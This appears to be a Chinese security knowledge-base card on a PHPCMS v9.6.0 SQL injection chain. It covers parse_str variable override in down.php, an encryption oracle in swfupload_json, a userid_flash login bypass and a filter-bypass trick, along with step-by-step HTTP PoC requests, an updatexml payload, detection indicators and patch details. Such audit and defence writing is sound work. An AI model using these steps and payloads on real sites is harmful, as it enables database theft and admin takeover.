---
id: web-generic-sqli-phpcms960-down-ak-parse-str
title: PHPCMS v9.6.0 前台 SQL 注入：down.php 解密 a_k → parse_str 变量覆盖 $id → get_one/sqls 未过滤拼接（swfupload_json 加密 oracle + userid_flash 登录绕过）
type: scenario
domain: web
path: web/generic/sqli
technique: phpcms960-down-ak-parse-str-sqli
tags:
- php
- phpcms
- sqli
- parse-str
- variable-override
- sys-auth
- swfupload-json
- safe-replace
- auth-bypass
- code-audit
- cms
cve: []
severity: high
confidence: medium
affected_versions: PHPCMS v9.6.0（v9.6.1 修复）
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1297
  verified_at: '2026-12-15T07:53:53+08:00'
  notes: 已对照原文核对：down.php init a_k sys_auth DECODE→parse_str→get_one/sqls 报错注入、swfupload_json src 加密 oracle、wap siteid/userid_flash 登录绕过、mood 替代入口、v9.6.1 补丁与原文及 23 张图一致；affected_versions 保留 PHPCMS v9.6.0（v9.6.1 修复）；原文无现成完整 PoC，未实测
url: /docs/web/generic/sqli/web-generic-sqli-phpcms960-down-ak-parse-str/
draft: false
kb_aliases:
- PHPCMS 9.6.0 SQL 注入
- PHPCMS down.php a_k SQL 注入
- parse_str 变量覆盖 SQL 注入
- PHPCMS sys_auth 加密 oracle
- swfupload_json src 加密 payload
- userid_flash 绕过登录
- PHPCMS mood_id 加密入口
---

## 一句话结论

PHPCMS v9.6.0 `phpcms/modules/content/down.php::init()` 把 GET 参数 `a_k` 用默认 key（`pc_base::load_config('system','auth_key')`）做 `sys_auth(...,'DECODE')` 后直接 `parse_str($a_k)`：既产生变量覆盖，又让解密数据里的 `$id` 未经 `intval` 进入 `$this->db->get_one(array('id'=>$id))` → `sqls()` 用 `"`$key` = '$val'"` 直接拼接，形成报错型 SQL 注入。攻击者用站内 `param::set_cookie`（内部 `sys_auth($value,'ENCODE')`）当加密 oracle 生成含 payload 的 `a_k`：先用 `wap/index.php?siteid=1` 的 Set-Cookie 密文填 `userid_flash` 绕过 `attachments` 登录检测，再用 `swfupload_json` 的 `$_GET['src']`（经 `safe_replace` 可构造绕过）把 `&id=...updatexml(...)#` 塞进加密后的 `att_json`，最后把该密文交给 `down.php::init()` 的 `a_k` 触发注入。

## 原理

- **注入点**：`content/down.php::init()`（图 08）依次执行 `$a_k = trim($_GET['a_k'])` → `$a_k = sys_auth($a_k,'DECODE',pc_base::load_config('system','auth_key'))` → `unset($i,$m,$f)` → `parse_str($a_k)`。之后只有 `if(isset($i)) $i = $id = intval($i);`，若没有 `i` 则 `$id` 保持 `parse_str` 写入的值；最终 `$rs = $this->db->get_one(array('id'=>$id))`。
- **SQL 拼接 sink**：`get_one($where)` 在 `is_array($where)` 时调 `sqls($where, 'AND')`；`sqls()` 中 `$sql .= $sql ? "$font \`$key\` = '$val'" : "\`$key\` = '$val'"`，`$val` 无转义直接进单引号内 → 闭合引号即报错型注入（payload 形如 `id=27' and updatexml(1,concat(1,(user())),1)#`）。
- **加密像的构造（核心难点）**：`sys_auth($string, 'OPERATION', $key = '')` 不传 key 时默认用 `system.auth_key`（图 10）。因此不必知道 auth_key，只要找站内以可控字符串调用 `sys_auth(...,'ENCODE')` 的入口——`param::set_cookie($var,$value)` 就对 `$value` 做 `sys_auth($value,'ENCODE')` 并写入 Cookie（图 11）。
  - **入口一 `attachment/attachments.php::swfupload_json()`**（图 13）：`$arr['aid']=intval($_GET['aid']); $arr['src']=safe_replace(trim($_GET['src'])); $arr['filename']=urlencode(safe_replace($_GET['filename'])); $json_str=json_encode($arr); param::set_cookie('att_json',$json_str);` —— `src` 可控，加密后放进 `att_json` Cookie。加密前的 JSON 里塞入 `&id=...`，解密后 `parse_str` 会按 `&` 拆出 `id` 变量。
  - **`safe_replace` 黑名单绕过**：`safe_replace` 是 `str_replace` 删除型过滤（`%20`、`%27`、`%2527`、`*`、`'`、`;`、`<`、`>`、`{`、`}`、`\` 等，图 14）。由于只是子串删除，可在 payload 中嵌套/重叠这些被删子串，使删除后拼回目标串：例如想留下 `%27` 就写 `%2%277`（其中 `%27` 被删后剩 `%2`+`7` = `%27`）；随后 `parse_str` 还会做一次 URL 解码，把 `%27` 还原成 SQL 里的单引号。图 08 调试可见解密后的 `a_k` 形如 `{"aid":1,"src":"&id=%27 and updatexml(1,concat(1,(user())),1)#&m=1&f=haha&modelid=2&catid=7..."`。
  - **attachments 登录检测绕过**：`attachments::__construct()`（图 15）取 `$this->userid = $_SESSION['userid'] ? ... : (param::get_cookie('userid') ? ... : sys_auth($_POST['userid_flash'],'DECODE'))`，`empty($this->userid)` 就 `showmessage('please_login')`。所以只要 `$_POST['userid_flash']` 能被 `sys_auth` 解出非空值即可。这个密文可从 `wap/index.php::__construct` 拿：它执行 `param::set_cookie('siteid', $_GET['siteid'])`（图 12/17/18），请求 `index.php?m=wap&c=index&a=init&siteid=1` 时即使 WAP 模块被禁用（响应「您访问的站点不存在或者未开启wap访问」），响应头仍带 `Set-Cookie: <cookie_pre>siteid=<sys_auth 加密的 "1">`，把它原样作为 `userid_flash` 即可通过登录检测。`siteid` 虽经 `intval` 不能放 payload，但用作「能解密出非空串」的凭证足够。
  - **未公开的替代入口 `mood/index.php::post`**（图 19/20）：`mood_id` 来自 `$_GET['id']`（需过 `/^[a-z0-9_\-]+$/i`），`__construct` 用 `id_decode` 拆成 catid/contentid/siteid；`post()` 校验 cookie 中 `in_array($this->mood_id, $cookie)` 与 `key` 在 1..10 后执行 `param::set_cookie('mood_id', $cookies.','.$mood_id)`，同样直接输出 sys_auth 加密串，可在 WAP 模块代码被删时用于登录检测绕过。
- **完整链（图 16）**：① `wap/index.php` 拿 `sys_auth('1')` 密文 → ② `attachments.php` 用 `userid_flash` 过登录检测，`swfupload_json` 把含 `&id=...` 的 `src` 加密进 `att_json` → ③ `content/down.php::init()` 解密 `a_k`、`parse_str` 变量覆盖 `$id` → 未过滤进 `get_one`/`sqls` 报错注入。
- **v9.6.1 修复**（图 23 diff）：`init()` 在 `parse_str` 前加 `$a_k = safe_replace($a_k);`，并对 `$id`、`$modelid`、`$catid` 做 `intval($id)`/`intval($modelid)`/`intval($catid)`，双重过滤后注入消失。

## 触发条件

- 目标为 PHPCMS v9.6.0（v9.6.1 已修）；`index.php?m=content&c=down&a=init` 可访问。
- `wap` 或 `mood` 模块控制器可访问以获取 sys_auth 加密串（默认安装 WAP 站点「关闭」仍会给 Set-Cookie）；`attachment/attachments.php::swfupload_json` 可访问。
- 站点开启 MySQL 报错回显（如 updatexml 报错注入）或可用时间盲注替代。
- 攻击者可设置/提交 Cookie、POST 参数；不要求已知 auth_key。

## 利用步骤

1. 取 `sys_auth('1')` 密文：`GET /index.php?m=wap&c=index&a=init&siteid=1`，从响应 `Set-Cookie: <cookie_pre>siteid=<密文>` 拿到（WAP 关闭/404 状态不影响响应头）。WAP 被删时改走 `mood/index.php`（构造 `mood_id` 等参数让 `post()` 输出加密 `mood_id` cookie）。
2. 构造 `src`：在 JSON 内注入 `&id=27' and updatexml(1,concat(1,(user())),1)#`，按 `safe_replace` 的删除规则改写字符（如 `%27` 写成 `%2%277`，使过滤后拼回 `%27`，等 `parse_str` 解码回单引号）。
3. 请求 `swfupload_json`：`GET /index.php?m=attachment&c=attachments&a=swfupload_json&aid=1&filename=x&src=<payload>&...` 并在 POST/Cookie 提供 `userid_flash=<第1步密文>` 过登录检测；响应 `Set-Cookie: att_json=<加密 JSON 的密文>`（也可从后续 att_json cookie 拿）。
4. 把 `att_json` 的密文 URL 编码后作为 `a_k` 请求 `GET /index.php?m=content&c=down&a=init&a_k=<密文>`：服务端 `sys_auth DECODE` → `parse_str` 得到 `$id=27' and updatexml(...)#` → `get_one(array('id'=>$id))` → 报错注入。
5. 按需改 payload 读库（如 `user()`、`database()`、表名/管理员 session 等；后续可用于伪造后台 Cookie 见关联卡）。

## PoC

```text
# 1) 取 sys_auth 加密的 "1"（siteid=1）
GET /index.php?m=wap&c=index&a=init&siteid=1 HTTP/1.1
Host: target
→ 200 + Set-Cookie: <cookie_pre>siteid=<CIPHER_1>   （即使 WAP 关闭）

# 2) 用该密文过 attachments 登录检测，并让 swfupload_json 把 src 加密写进 att_json
GET /index.php?m=attachment&c=attachments&a=swfupload_json&aid=1&filename=x
    &src=&id=%2%277 and updatexml(1,concat(1,(user())),1)%23... HTTP/1.1
Host: target
Cookie: XDEBUG_SESSION=PHPSTORM
Content-Type: application/x-www-form-urlencoded

userid_flash=<CIPHER_1>
→ Set-Cookie: att_json=<CIPHER_PAYLOAD>

# 3) 把 att_json 密文（URL 编码）当 a_k 交给 down.php::init
GET /index.php?m=content&c=down&a=init&a_k=<URLENCODE(CIPHER_PAYLOAD)> HTTP/1.1
Host: target

# 解密后的 a_k 形如：
# {"aid":1,"src":"&id=%27 and updatexml(1,concat(1,(user())),1)#&m=1&f=haha&modelid=2&catid=7..."}
# parse_str 后 $id = "27' and updatexml(1,concat(1,(user())),1)#"
# → get_one(array('id'=>$id)) → sqls(): `id` = '...' → 报错注入
```

注意：原文未给出可直接复制的一键 PoC（各步参数需按实际 cookie_pre 与响应中密文替换，`src` 的 `&`/`%` 需按请求编码调整）；上面的密文变量为占位。

## 变体与关联

- 同一 `a_k` 链路在下一版 PHPCMS v9.6.1 上被用于任意文件读取（down.php download() + `ph>p` 绕过）：[[web-php-file-inclusion-phpcms961-down-ak-arbitrary-file-read-bypass]]（其卡内所述「上篇 SQL 注入攻击链前两步」即本卡 ①②）。
- SQL 注入读管理员 session 后伪造后台 Cookie：[[web-generic-auth-phpcms-admin-session-cookie-forge]]。
- 同 CMS 其它注入：[[web-generic-sqli-phpcms962-member-auth-cookie-sqli]]（v9.6.2 伪造 auth cookie 解出未过滤 userid）。
- 同源上传链：[[web-generic-file-upload-phpcms9-member-register-editor-remote-copy-php]]（PHPCMS 9.6 前台注册 editor 远程本地化）。
- 变量覆盖类对照：[[web-php-var-overwrite-parse-str-querystring-key-check]]。
- 变体：把 `src` 换成 `filename`/其它 set_cookie 入口；把 `id` 换成 `modelid`/`catid` 等其它键；报错不可用时改时间盲注；无 wap/mood 时用 `userid_flash` 任意可解密非空值（若已知 auth_key 可自造）。

## 检测与防御

- 检测：`m=content&c=down&a=init` 请求的 `a_k` 很长/含非标准 base64 密文；`swfupload_json` 的 `src` 含 `&id`、`updatexml`、`%27`、`%2%27` 等重叠片段；`userid_flash` 与 `siteid`/`mood_id` cookie 密文相同；响应出现 MySQL 报错。
- 检测：同一 IP 会话状态下 `v9_session`/`att_json` 相关异常；`safe_replace` 类过滤处的二次编码字符（`%2527`、`%2%277`）。
- 防御：升级 PHPCMS v9.6.1+（`safe_replace` + `intval`）；对 `sys_auth` 解密结果绝不做 `parse_str` 变量注册（改用白名单数组解析）；所有 DB 查询参数化；关闭错误回显；WAF 拦 `a_k`/`src` 中引号、注释符、编码变体；`auth_key` 保密并定期轮换。
